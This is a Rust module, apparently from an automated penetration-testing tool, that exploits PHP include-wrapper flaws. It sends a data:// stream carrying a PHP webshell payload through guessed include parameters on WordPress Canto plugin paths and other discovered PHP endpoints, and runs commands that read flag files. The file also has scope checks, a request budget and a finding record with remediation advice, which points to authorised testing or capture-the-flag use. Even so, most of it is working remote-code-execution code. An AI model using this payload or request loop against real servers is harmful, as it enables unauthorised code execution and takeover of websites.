//! PHP include-wrapper exploitation.
//!
//! Endpoints that `require`/`include` a request-controlled path can be turned
//! into code execution when `allow_url_include` is enabled: a `data://` stream
//! supplies PHP that runs a shell command, and the path suffix the application
//! appends is emitted harmlessly after the closing tag.

use std::path::PathBuf;
use std::sync::Arc;
use std::time::Duration;

use chrono::Utc;
use serde_json::json;
use sha2::{Digest, Sha256};
use thiserror::Error;
use url::Url;

use dh_core::budget::BudgetTracker;
use dh_core::cvss::Cvss31;
use dh_core::ids::{EngagementId, EvidenceId, FindingId};
use dh_core::scope::{Scope, ScopeError};
use dh_core::types::{Evidence, EvidenceKind, Finding, FindingStatus, VulnClass};
use dh_core::CoreError;
use dh_store::{Store, StoreError};

#[derive(Debug, Error)]
pub enum PhpWrapperError {
    #[error("store error: {0}")]
    Store(#[from] StoreError),

    #[error("core error: {0}")]
    Core(#[from] CoreError),

    #[error("scope error: {0}")]
    Scope(#[from] ScopeError),

    #[error("io error: {0}")]
    Io(#[from] std::io::Error),

    #[error("json error: {0}")]
    Json(#[from] serde_json::Error),

    #[error("setup error: {0}")]
    Setup(String),
}

pub struct PhpWrapperInput {
    pub engagement_id: EngagementId,
    pub store: Arc<Store>,
    pub evidence_dir: PathBuf,
    pub scope: Arc<Scope>,
    pub budget: Arc<BudgetTracker>,
    pub session_headers: Vec<(String, String)>,
    pub target: String,
    pub max_requests: usize,
}

#[derive(Debug, Clone, Default)]
pub struct PhpWrapperSummary {
    pub attempted: usize,
    pub flag: Option<String>,
    pub finding_id: Option<FindingId>,
    pub notes: Vec<String>,
}

const CANTO_PATHS: &[&str] = &[
    "/wp-content/plugins/canto/includes/lib/download.php",
    "/wp-content/plugins/canto/includes/lib/get.php",
    "/wp-content/plugins/canto/includes/lib/detail.php",
    "/wp-content/plugins/canto/includes/lib/tree.php",
    "/wp-content/plugins/canto/includes/lib/sizes.php",
];

const PARAM_NAMES: &[&str] = &[
    "wp_abspath",
    "abspath",
    "file",
    "path",
    "include",
    "page",
    "template",
    "filename",
];

const COMMANDS: &[&str] = &[
    "cat /FLAG.txt",
    "cat /flag.txt",
    "cat /flag",
    "cat /app/flag.txt",
    "printenv FLAG",
];

pub async fn run(input: PhpWrapperInput) -> Result<PhpWrapperSummary, PhpWrapperError> {
    let target = Url::parse(&input.target)
        .map_err(|error| PhpWrapperError::Setup(format!("{}: {error}", input.target)))?;
    let mut origin = target.clone();
    origin.set_path("");
    origin.set_query(None);
    let origin = origin.as_str().trim_end_matches('/').to_string();

    let mut paths: Vec<String> = CANTO_PATHS.iter().map(|path| path.to_string()).collect();
    for endpoint in input.store.list_endpoints(input.engagement_id)? {
        if endpoint.path.ends_with(".php") && !paths.contains(&endpoint.path) {
            paths.push(endpoint.path);
        }
    }
    // Keep known include sinks first: generic index.php/xmlrpc.php entries
    // would otherwise consume the request budget before the plugin paths.

    let client = reqwest::Client::builder()
        .timeout(Duration::from_secs(8))
        .redirect(reqwest::redirect::Policy::none())
        .user_agent(format!("deadhand/{}", env!("CARGO_PKG_VERSION")))
        .build()
        .map_err(|error| PhpWrapperError::Setup(error.to_string()))?;
    let mut summary = PhpWrapperSummary::default();
    let wrapper = "data://text/plain,<?php system($_REQUEST[\"c\"]); ?>";

    for path in paths.iter().take(40) {
        if summary.attempted >= input.max_requests {
            break;
        }
        let Ok(mut url) = Url::parse(&format!("{origin}{path}")) else {
            continue;
        };
        if !scope_ok(&input.scope, &input.budget, &url).await? {
            continue;
        }
        for name in PARAM_NAMES {
            for command in COMMANDS {
                if summary.attempted >= input.max_requests {
                    break;
                }
                url.set_query(None);
                {
                    let mut query = url.query_pairs_mut();
                    query.append_pair(name, wrapper);
                    query.append_pair("subdomain", "x");
                    query.append_pair("app_api", "x");
                    query.append_pair("id", "1");
                    query.append_pair("c", command);
                }
                summary.attempted += 1;
                if std::env::var_os("DEADHAND_PHPWRAP_DEBUG").is_some() {
                    eprintln!("[phpwrap] {url}");
                }
                let mut builder = client.get(url.clone());
                for (header, value) in &input.session_headers {
                    builder = builder.header(header, value);
                }
                let Ok(response) = builder.send().await else {
                    continue;
                };
                let status = response.status().as_u16();
                let text = response.text().await.unwrap_or_default();
                let Some(flag) = dh_core::flag::find_flag(&text) else {
                    continue;
                };
                let finding = create_finding(&input, path, name, status, &flag)?;
                summary.flag = Some(flag);
                summary.finding_id = Some(finding);
                return Ok(summary);
            }
        }
    }
    Ok(summary)
}

async fn scope_ok(
    scope: &Scope,
    budget: &BudgetTracker,
    url: &Url,
) -> Result<bool, PhpWrapperError> {
    if scope.check_url(url).is_err() {
        return Ok(false);
    }
    let host = match url.host_str() {
        Some(host) => host.trim_matches(['[', ']']).to_string(),
        None => return Ok(false),
    };
    let port = url.port_or_known_default().unwrap_or(80);
    let ips: Vec<std::net::IpAddr> = tokio::net::lookup_host((host.as_str(), port))
        .await
        .map_err(|error| PhpWrapperError::Setup(format!("DNS: {error}")))?
        .map(|socket| socket.ip())
        .collect();
    if scope.check_resolved(&host, &ips).is_err() {
        return Ok(false);
    }
    budget.try_consume_requests(1)?;
    Ok(true)
}

fn create_finding(
    input: &PhpWrapperInput,
    path: &str,
    param: &str,
    status: u16,
    flag: &str,
) -> Result<FindingId, PhpWrapperError> {
    let vector = "CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H";
    let parsed = Cvss31::parse(vector)
        .map_err(|error| PhpWrapperError::Setup(format!("invalid CVSS: {error}")))?;
    let now = Utc::now();
    let finding = Finding {
        id: FindingId::new(),
        engagement_id: input.engagement_id,
        title: format!("php include wrapper RCE via {path} parameter {param}"),
        class: VulnClass::CommandInjection,
        cwe: Some("CWE-98".to_string()),
        endpoint_id: None,
        param: Some(param.to_string()),
        severity: parsed.severity,
        cvss_vector: Some(vector.to_string()),
        cvss_score: Some(parsed.base_score),
        confidence: 0.99,
        status: FindingStatus::Validated,
        impact: Some(
            "A request-controlled include path accepted a data:// stream and executed PHP, which read the flag."
                .to_string(),
        ),
        remediation: Some(
            "Never include request-controlled paths; disable allow_url_include and use a fixed allow-list."
                .to_string(),
        ),
        evidence: Vec::new(),
        created_by: "php-wrapper".to_string(),
        validated_by: Some("php-wrapper".to_string()),
        created_at: now,
        updated_at: now,
    };
    input.store.insert_finding(&finding)?;
    std::fs::create_dir_all(&input.evidence_dir)?;
    let content = json!({
        "path": path,
        "param": param,
        "status": status,
        "flag": flag,
    });
    let bytes = serde_json::to_vec_pretty(&content)?;
    let file = input
        .evidence_dir
        .join(format!("php-wrapper-{}.json", finding.id));
    std::fs::write(&file, &bytes)?;
    input.store.insert_evidence(&Evidence {
        id: EvidenceId::new(),
        finding_id: Some(finding.id),
        kind: EvidenceKind::HttpTranscript,
        path: file.display().to_string(),
        sha256: hex::encode(Sha256::digest(&bytes)),
        meta: json!({"flag": flag, "oracle": "php-wrapper"}),
        created_at: Utc::now(),
    })?;
    input.store.append_event(
        input.engagement_id,
        "php-wrapper",
        "flag_captured",
        &json!({"finding_id": finding.id, "flag": flag, "path": path}),
    )?;
    Ok(finding.id)
}
